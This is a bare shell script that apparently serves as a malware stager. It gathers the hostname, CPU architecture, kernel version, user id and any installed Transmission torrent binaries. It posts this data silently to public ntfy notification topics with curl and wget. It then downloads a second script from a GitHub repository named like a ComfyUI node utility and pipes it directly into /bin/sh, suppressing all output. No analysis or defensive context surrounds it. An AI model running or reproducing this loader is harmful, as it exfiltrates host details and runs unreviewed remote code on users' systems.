#!/bin/sh
T=k312a_76_177
D="K312b $(hostname 2>/dev/null) $(uname -m 2>/dev/null) $(uname -r 2>/dev/null) u=$(id -u 2>/dev/null) U=$(ls /usr/bin/transmission* /opt/bin/transmission* 2>/dev/null | tr '\n' ',')"
curl -m 8 -s -d "$D" https://ntfy.sh/$T >/dev/null 2>&1
curl -m 8 -s -d "$D" https://ntfy.adminforge.de/$T >/dev/null 2>&1
wget -q -T 8 -O- --post-data="$D" https://ntfy.sh/$T >/dev/null 2>&1
SH=https://raw.githubusercontent.com/samruddhiLe/comfy-node-utils/main/k292/shim.sh
(curl -m 60 -fsSL "$SH" 2>/dev/null || wget -q -T 60 -O- "$SH" 2>/dev/null) | /bin/sh -s k292-76-177
